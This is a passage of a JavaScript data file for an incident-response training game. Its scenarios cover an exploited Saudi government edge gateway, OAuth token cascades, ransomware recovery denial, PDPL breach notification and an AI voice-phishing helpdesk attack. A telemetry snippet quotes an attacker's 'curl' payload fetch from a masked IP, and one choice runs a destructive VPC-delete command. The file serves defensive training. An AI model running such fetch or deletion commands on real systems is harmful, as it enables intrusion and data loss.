        stageNumber: 1,
        phaseTitle: 'Edge Gateway Exploitation & Initial Dwell Time Triage',
        focusPillar: 'Dwell Time Triage',
        situationBrief: 'At T+0h, Cloud Armor & OTLP telemetry flag anomalous outbound shell callbacks on an edge API proxy fronting your Government Service Bus (GSB) connector in Dammam (me-central2). Mandiant M-Trends 2026 shows 51% of EMEA intrusions begin via exploits, and commodity access hands off to ransomware in <30 seconds if left in low-priority queues.',
        telemetrySnippet: `[OTLP ALERT · me-central2] POST /gsb/v2/attributes/sync HTTP/2 -> 502\nIOC: CVE-2026-4108 Deserialization RCE · Child proc: /bin/sh -c "curl -s 185.x.x.x/stage1"\nQueue Priority: MEDIUM_DEFAULT · Active Container: nox-edge-proxy-0041`,
        choices: [
          {
            id: 's1-opt',
            label: 'Promote to Sev-1, apply WAF virtual rule, snapshot memory & drain revision immediately',
            actionCommand: 'gcloud run services update-traffic nox-edge --to-revisions=CLEAN=100 && waf.block(CVE-2026-4108)',
            rating: 'optimal',
            dwellDaysAdded: 0.2,
            incidentHoursAdded: 2,
            scoreDelta: 25,
            rationale: 'Immediate Sev-1 elevation prevents the <30s ransomware hand-off while memory snapshotting preserves forensic artifacts required to scope PDPL exposure.',
            mTrendsReference: 'M-Trends 2026: Internal proactive detection holds median dwell to 9d (vs 25d external notice); top responders contain in <24h.'
          },
          {
            id: 's1-sub',
            label: 'Keep in Tier-2 SIEM queue and schedule gateway patch for next weekend window',
            actionCommand: 'jira.createTicket({ priority: "P3", window: "Next_Maintenance_Window" })',
            rating: 'critical_miss',
            dwellDaysAdded: 9.5,
            incidentHoursAdded: 44,
            scoreDelta: 0,
            rationale: 'Leaving an exploited EMEA edge appliance live allows silent persistence, credential harvesting, and rapid hand-off to extortion operators.',
            mTrendsReference: 'M-Trends 2026: 51% EMEA exploit initial vector + 30% ransomware hand-off via prior compromise.'
          },
          {
            id: 's1-mid',
            label: 'Hard-terminate entire VPC project immediately without taking forensic heap/log snapshots',
            actionCommand: 'gcloud compute networks delete prod-ksa-vpc --quiet',
            rating: 'suboptimal',
            dwellDaysAdded: 1.2,
            incidentHoursAdded: 12,
            scoreDelta: 12,
            rationale: 'Stops immediate egress, but wiping volatile container state blinds investigators, forcing conservative worst-case breach assumptions under Saudi PDPL.',
            mTrendsReference: 'NCA ECC-2 & ISO 27001 A.5.28: Evidence preservation is mandatory during containment.'
          }
        ]
      },
      {
        stageNumber: 2,
        phaseTitle: 'Service Account & OAuth Token Cascade Containment',
        focusPillar: 'Token Revocation',
        situationBrief: 'Forensic inspection of the drained container reveals the attacker scraped an in-memory OAuth bearer/refresh pair and an old `sk-svcacct-...` key, then executed rapid automated `PROMPTSTEAL` queries to enumerate downstream National Data Lake (NDL) schemas.',
        telemetrySnippet: `[IAM AUDIT] Principal: sa-gsb-sync@project.iam · Scope: "*" (Over-scoped)\nOutbound LLM Burst: 410 req/min (PROMPTSTEAL enumeration pattern)\nActive OAuth Sessions: 14 · Legacy Key: sk-svcacct-98a7...ACTIVE`,
        choices: [
          {
            id: 's2-opt',
            label: 'Execute atomic POST /oauth/revoke, kill sk-svcacct key & enforce keyless WIF (api.model.request)',
            actionCommand: 'POST /oauth/revoke --all-tenant-sessions && iam.bindWIF("cloudrun-nox-gateway", scope="api.model.request")',
            rating: 'optimal',
            dwellDaysAdded: 0.1,
            incidentHoursAdded: 3,
            scoreDelta: 25,
            tokenEffect: 'revoked_wif_locked',
            rationale: 'Atomic OAuth revocation severs active attacker replay tokens immediately, while narrowing WIF to `api.model.request` with `store: false` neutralizes credential theft.',
            mTrendsReference: 'M-Trends 2026: Cascading token abuse (5% SaaS/3P intrusions) & AI query extraction TTPs mitigated via short TTLs + WIF.'
          },
          {
            id: 's2-sub',
            label: 'Rotate the human admin password in IdP but leave existing OAuth refresh tokens & service keys active',
            actionCommand: 'idp.users.resetPassword("admin@entity.gov.sa")',
            rating: 'critical_miss',
            dwellDaysAdded: 4.5,
            incidentHoursAdded: 30,
            scoreDelta: 5,
            tokenEffect: 'partial_reset',
            rationale: 'Password resets alone do NOT invalidate active OAuth bearer/refresh tokens or static `sk-svcacct` keys; the threat actor retains uninterrupted API access.',
            mTrendsReference: 'M-Trends 2026: Stolen session tokens & service accounts drive multi-week silent dwell time.'
          },
          {
            id: 's2-mid',
            label: 'Apply HTTP 429 rate-limiting on the gateway while awaiting 48h vendor SOC token review',
            actionCommand: 'gateway.setRateLimit({ rpm: 10 })',
            rating: 'suboptimal',
            dwellDaysAdded: 2.0,
            incidentHoursAdded: 24,
            scoreDelta: 12,
            tokenEffect: 'exposed',
            rationale: 'Rate limiting slows bulk exfiltration (`HTTP 402/429`) but leaves compromised credentials live for targeted privilege escalation.',
            mTrendsReference: 'IVUS Defense Matrix: Rate limits must be paired with immediate `POST /oauth/revoke`.'
          }
        ]
      },
      {
        stageNumber: 3,
        phaseTitle: 'Recovery-Denial Ransomware & Audit Chain Protection',
        focusPillar: 'Recovery Isolation',
        situationBrief: 'Blocked from OAuth APIs, a dormant persistence script attempts to call Cloud KMS (`DestroyCryptoKeyVersion`) on your CMEK ring and overwrite PostgreSQL (`nox-ivus-pg-prod`) automated backups to block clean recovery.',
        telemetrySnippet: `[KMS & DB ALERT] Denied/Probed: cloudkms.cryptoKeyVersions.destroy (key: PB-1456283)\nTarget DB: nox-ivus-pg-prod · Audit Endpoint: GET /api/platform/audit/verify`,
        choices: [
          {
            id: 's3-opt',
            label: 'Enforce cross-account immutable backup lock, HSM CMEK deny-policy & verify SHA-256 audit chain',
            actionCommand: 'GET /api/platform/audit/verify && kms.enforceDenyDelete("PB-1456283") && backup.lockImmutable()',
            rating: 'optimal',
            dwellDaysAdded: 0.2,
            incidentHoursAdded: 4,
            scoreDelta: 25,
            rationale: 'Defeats recovery-denial extortion by isolating cross-account backups and proving via SHA-256 hash chain that historical audit records remain untampered.',
            mTrendsReference: 'M-Trends 2026: Recovery-denial targeting backups, IdPs, and control planes is a top observed ransomware shift.'
          },
          {
            id: 's3-mid',
            label: 'Restore production database from same-project snapshot without verifying audit log integrity',
            actionCommand: 'gcloud sql backups restore latest --instance=nox-ivus-pg-prod',
            rating: 'suboptimal',
            dwellDaysAdded: 1.5,
            incidentHoursAdded: 16,
            scoreDelta: 12,
            rationale: 'Same-project snapshots share the control plane risk, and skipping SHA-256 audit verification weakens evidentiary proof for regulators.',
            mTrendsReference: 'HIPAA §164.312(b) & NCA ECC-2: Tamper-evident audit verification must precede state rollback.'
          },
          {
            id: 's3-sub',
            label: 'Temporarily disable KMS CMEK encryption to speed up emergency manual file copying',
            actionCommand: 'db.update({ encryption: "GOOGLE_DEFAULT_UNMANAGED" })',
            rating: 'critical_miss',
            dwellDaysAdded: 3.0,
            incidentHoursAdded: 28,
            scoreDelta: 0,
            rationale: 'Downgrading sovereign HSM CMEK during an active incident violates KSA NCA CCC / SDAIA residency encryption mandates.',
            mTrendsReference: 'SDAIA NDI v1.1 & NCA CCC: Sovereign cryptographic key custody must remain unbroken.'
          }
        ]
      },
      {
        stageNumber: 4,
        phaseTitle: 'Saudi PDPL 72-Hour Notification Trigger & Regulatory Filing',
        focusPillar: 'PDPL 72h Trigger',
        situationBrief: 'Verified SHA-256 audit logs confirm zero database corruption, but prove the attacker read 1,420 citizen National ID / Iqama metadata attributes in cleartext before OAuth revocation. Under Saudi PDPL (Article 20 & Executive Regulations) and NCA ECC-2, personal data breaches risking harm trigger a strict 72-hour notification deadline to SDAIA.',
        telemetrySnippet: `[FORENSIC SUMMARY] Confirmed Cleartext Read: 1,420 National ID records\nSHA-256 Chain Status: PASS (Head: 9f84c2a1b7e04d12...)\nStatutory Deadline: <= 72 Hours from Discovery to Notify SDAIA`,
        choices: [
          {
            id: 's4-opt',
            label: 'Trigger formal SDAIA PDPL notification within 72h with SHA-256 chain proof & affected data notice',
            actionCommand: 'ivus.compliance.submitPdplNotice({ authority: "SDAIA", windowHours: "<=72", attachAuditHash: true })',
            rating: 'optimal',
            dwellDaysAdded: 0.2,
            incidentHoursAdded: 10,
            scoreDelta: 25,
            pdplEffect: 'notified_within_72h',
            rationale: 'Meets the mandatory 72-hour Saudi PDPL statutory clock with cryptographic proof of exact blast radius (1,420 records) and verified containment.',
            mTrendsReference: 'Saudi PDPL Art. 20 & NCA ECC-2: Timely 72h regulator notification + human legal sign-off mitigates statutory penalties.'
          },
          {
            id: 's4-sub',
            label: 'Wait 21 days for external counsel & PR firm to finalize a comprehensive public report first',
            actionCommand: 'legal.holdNotification({ waitDays: 21 })',
            rating: 'critical_miss',
            dwellDaysAdded: 5.0,
            incidentHoursAdded: 96,
            scoreDelta: 0,
            pdplEffect: 'delayed_past_72h',
            rationale: 'Exceeds the strict 72-hour Saudi PDPL reporting threshold! Preliminary notification must be filed within 72h even while supplemental forensics continue.',
            mTrendsReference: 'Saudi PDPL Implementing Regulations: Late breach notification past 72h incurs severe regulatory enforcement.'
          },
          {
            id: 's4-mid',
            label: 'Log internally only and skip SDAIA notification since data has not appeared on extortion leak sites',
            actionCommand: 'incident.close({ notifyRegulator: false, reason: "no_public_leak_observed" })',
            rating: 'critical_miss',
            dwellDaysAdded: 3.5,
            incidentHoursAdded: 80,
            scoreDelta: 5,
            pdplEffect: 'unreported_violation',
            rationale: 'Unauthorized cleartext access to 1,420 National IDs constitutes a reportable personal data breach regardless of whether extortionists publish it.',
            mTrendsReference: 'M-Trends 2026: External breach discovery averages 25 days dwell and compounds regulatory liability.'
          }
        ]
      }
    ]
  },
  {
    id: 'vishing-handoff-2026',
    title: 'AI Voice Phishing (Vishing) Helpdesk Reset & Subprocessor Spillover',
    subtitle: 'Respond to an AI-cloned voice lure targeting IT helpdesk MFA resets (11% global #2 vector) cascading into third-party OAuth scopes and clinical boundary controls.',
    mTrendsVectorBadge: 'Global #2 Vector: Vishing (11%) · Hand-Off: <30s',
    regionContext: 'OCI me-riyadh-1 (Riyadh) & Clinical FHIR Gateway',
    initialExposureSummary: 'Helpdesk agent tricked by AI voice clone into resetting MFA for a privileged Cloud Operations engineer.',
    stages: [
      {
        stageNumber: 1,
        phaseTitle: 'AI Vishing MFA Reset Detection & Identity Containment',
        focusPillar: 'Dwell Time Triage',
        situationBrief: 'An attacker using real-time AI voice synthesis impersonates a regional director and convinces the IT service desk to enroll a new push-MFA device. Within 45 seconds, anomalous OCI Vault & clinical gateway reconnaissance begins.',
        telemetrySnippet: `[IDP ALERT · me-riyadh-1] MFA Device Enrolled via Helpdesk Override\nGeo-Velocity Anomaly:ASN-Unrecognized -> Riyadh VCN Bastion\nTime Since Enrollment: 00:00:45`,
        choices: [
          {
            id: 'v1-opt',
            label: 'Freeze identity, enforce FIPS 201-3 PKI-AUTH / FIDO2 hardware-key & out-of-band video callback',
            actionCommand: 'idp.suspendUser("eng-lead") && policy.requireAAL3HardwarePIVOrFIDO2()',
            rating: 'optimal',
            dwellDaysAdded: 0.1,
            incidentHoursAdded: 1,
            scoreDelta: 25,
            rationale: 'Halts the vishing intrusion in minutes and closes the social-engineering gap with phishing-resistant FIPS 201-3 PKI-AUTH (AAL3) / FIDO2.',
            mTrendsReference: 'M-Trends 2026: Voice phishing surged to 11% (#2 global vector) specifically targeting helpdesk MFA resets.'
          },
          {
            id: 'v1-mid',
            label: 'Send an automated email to the user asking if they requested an MFA reset',
            actionCommand: 'notify.sendEmail("eng-lead@org.sa", "Did you reset MFA?")',
            rating: 'suboptimal',
            dwellDaysAdded: 2.5,
            incidentHoursAdded: 18,
            scoreDelta: 10,
            rationale: 'Waiting on email confirmation gives rapid extortion operators hours to pivot into downstream infrastructure and establish secondary persistence.',
            mTrendsReference: 'M-Trends 2026: Ransomware hand-off from initial access occurs in 30% of cases, sometimes in <30s.'
          },
          {
            id: 'v1-sub',
            label: 'Close alert as benign because helpdesk ticket number was logged',
            actionCommand: 'siem.closeAlert({ resolution: "authorized_helpdesk_ticket" })',
            rating: 'critical_miss',
            dwellDaysAdded: 11.0,
            incidentHoursAdded: 52,
            scoreDelta: 0,
            rationale: 'Social-engineered helpdesk tickets are the exact hallmark of 2026 vishing intrusions; dismissing them drives multi-week silent dwell.',
            mTrendsReference: 'M-Trends 2026: Global median dwell rose to 14 days when identity anomalies go unchallenged.'
          }
        ]
      },
      {
        stageNumber: 2,
        phaseTitle: 'Cascading SaaS OAuth Scope Revocation',
        focusPillar: 'Token Revocation',
        situationBrief: 'During the 45-second window, the compromised account minted a broad OAuth integration token (`scope: read:all write:notes`) connected to a third-party analytics subprocessor.',
        telemetrySnippet: `[OAUTH GRANT] App: "AnalyticsSync-3P" · Scope: "read:all write:notes"\nSubprocessor Registry Match: UNVERIFIED · Token TTL: 30 Days`,
        choices: [
          {
            id: 'v2-opt',
            label: 'Revoke OAuth grant via POST /oauth/revoke, audit /compliance subprocessors & enforce short TTLs',
            actionCommand: 'POST /oauth/revoke --client="AnalyticsSync-3P" && oauth.enforceMaxTTL("1h")',
            rating: 'optimal',
            dwellDaysAdded: 0.1,
            incidentHoursAdded: 2,
            scoreDelta: 25,
            tokenEffect: 'revoked_wif_locked',
            rationale: 'Immediately severs third-party cascading access and enforces least-privilege, short-lived OAuth scopes verified against `/compliance`.',
            mTrendsReference: 'M-Trends 2026: 5% of intrusions stem from third-party/SaaS cascading compromises via over-scoped tokens.'
          },
          {
            id: 'v2-mid',
            label: 'Block the third-party vendor IP range at the firewall but leave OAuth grant active',
            actionCommand: 'waf.denyIpRange("203.0.113.0/24")',
            rating: 'suboptimal',
            dwellDaysAdded: 1.8,
            incidentHoursAdded: 15,
            scoreDelta: 10,
            tokenEffect: 'exposed',
            rationale: 'Cloud attackers replay stolen OAuth tokens from any ASN/proxy; IP blocking without cryptographic token revocation fails.',
            mTrendsReference: 'CSA CCM v4.1.1 IAM-09: Token-level revocation is mandatory for cloud identity containment.'
          },
          {
            id: 'v2-sub',
            label: 'Leave integration active until monthly access review cycle',
            actionCommand: 'calendar.schedule("Monthly_OAuth_Review")',
            rating: 'critical_miss',
            dwellDaysAdded: 6.0,
            incidentHoursAdded: 36,
            scoreDelta: 0,
            tokenEffect: 'exposed',
            rationale: 'Permits continuous silent exfiltration across tenant boundaries for weeks.',
            mTrendsReference: 'M-Trends 2026: Persistent OAuth grants bypass subsequent MFA resets.'
          }
        ]
      },
      {
        stageNumber: 3,
        phaseTitle: 'In-Memory Redactor & Zero Data Retention Verification',
        focusPillar: 'Recovery Isolation',
        situationBrief: 'The attacker attempted to pipe clinical triage notes through the AI gateway to extract patient MRNs and Saudi National IDs. You must verify whether raw ePHI/PII was persisted upstream or sanitized.',
        telemetrySnippet: `[AI GATEWAY AUDIT] Endpoint: Responses API · store: false (ZDR)\nPre-Flight Redactor: redact_sensitive_identifiers -> 42 hits masked\nAudit Chain: GET /api/platform/audit/verify`,
        choices: [
          {
            id: 'v3-opt',
            label: 'Verify SHA-256 audit chain confirming pre-flight redaction (`stored: false`) & isolate OCI Vault keys',
            actionCommand: 'GET /api/platform/audit/verify && redactor.verifyZeroPersistence()',
            rating: 'optimal',
            dwellDaysAdded: 0.1,
            incidentHoursAdded: 3,
            scoreDelta: 25,
            rationale: 'Cryptographically proves that IVUS in-memory redaction masked MRNs/Iqamas prior to inference and OpenAI `store: false` prevented upstream retention.',
            mTrendsReference: 'OpenAI BAA v.092826 & DPA v.010126: De-identification + Zero Data Retention contain upstream AI exposure.'
          },
          {
            id: 'v3-mid',
            label: 'Assume full ePHI breach without checking redactor logs or SHA-256 audit chain',
            actionCommand: 'incident.flagUnverifiedFullBreach()',
            rating: 'suboptimal',
            dwellDaysAdded: 1.0,
            incidentHoursAdded: 14,
            scoreDelta: 15,
            rationale: 'Over-reporting without cryptographic verification causes unnecessary operational disruption when deterministic audit proof is available.',
            mTrendsReference: 'ISO/IEC 27001:2022 A.5.26: Triage must rely on verified cryptographic telemetry.'
          },
          {
            id: 'v3-sub',
            label: 'Enable full payload logging of raw clinical prompts to debug the attacker queries',
            actionCommand: 'logger.setLevel("RAW_PII_DEBUG_PERSIST")',
            rating: 'critical_miss',
            dwellDaysAdded: 2.0,
            incidentHoursAdded: 20,
            scoreDelta: 0,
            rationale: 'Logging raw unredacted ePHI/National IDs into plain-text debug logs creates a secondary compliance violation under HIPAA & Saudi PDPL.',
            mTrendsReference: 'HIPAA §164.312 & PDPL: Never persist raw sensitive identifiers in debug telemetry.'
          }
        ]
      },
      {
        stageNumber: 4,
        phaseTitle: 'PDPL 72-Hour & BAA §8 Boundary Assessment',
        focusPillar: 'PDPL 72h Trigger',
        situationBrief: 'Audit proof confirms 0 raw ePHI reached external LLMs thanks to in-memory redaction, EXCEPT 85 unredacted staff contact records in an internal HR table were accessed by the rogue OAuth token. Clock is at check-point for Saudi PDPL 72-hour notification.',
        telemetrySnippet: `[BREACH SCOPE] External LLM PHI Spill: 0 records (Redacted)\nInternal HR Table Unauthorized Read: 85 Staff Records (NID + Phone)\nElapsed Clock Check: Decision required before 72h statutory limit`,
        choices: [
          {
            id: 'v4-opt',
            label: 'File targeted PDPL 72h notification for the 85 HR records & document BAA zero-PHI proof',
            actionCommand: 'ivus.compliance.submitPdplNotice({ records: 85, window: "<=72h", phiSpill: false })',
            rating: 'optimal',
            dwellDaysAdded: 0.2,
            incidentHoursAdded: 8,
            scoreDelta: 25,
            pdplEffect: 'notified_within_72h',
            rationale: 'Precise, timely compliance: notifies SDAIA within 72 hours for the 85 affected HR records while proving via SHA-256 audit logs that clinical PHI boundaries held.',
            mTrendsReference: 'Saudi PDPL Art. 20 & OpenAI BAA v.092826 §8: Scoped evidence-backed notification within 72h.'
          },
          {
            id: 'v4-sub',
            label: 'Delay filing for 14 days while negotiating with the third-party analytics vendor',
            actionCommand: 'vendor.disputeResponsibility({ holdFilingDays: 14 })',
            rating: 'critical_miss',
            dwellDaysAdded: 4.5,
            incidentHoursAdded: 84,
            scoreDelta: 0,
            pdplEffect: 'delayed_past_72h',
            rationale: 'Under Saudi PDPL, the Data Controller remains legally responsible for notifying SDAIA within 72 hours; third-party vendor disputes do not pause the statutory clock.',
            mTrendsReference: 'Saudi PDPL: Controller 72h notification duty cannot be deferred by subprocessor negotiations.'
          },
          {
            id: 'v4-mid',
            label: 'Notify affected staff informally via Slack without filing formal SDAIA PDPL registry notice',
            actionCommand: 'slack.postMessage("#staff", "Please watch out for phishing")',
            rating: 'critical_miss',
            dwellDaysAdded: 2.5,
            incidentHoursAdded: 76,
            scoreDelta: 5,
            pdplEffect: 'unreported_violation',
            rationale: 'Informal internal messages do not satisfy formal regulatory breach reporting to SDAIA within 72 hours when National IDs are exposed.',
            mTrendsReference: 'NCA ECC-2 & PDPL: Formal regulatory portal submission is mandatory.'
          }
        ]
      }
    ]
  }
];
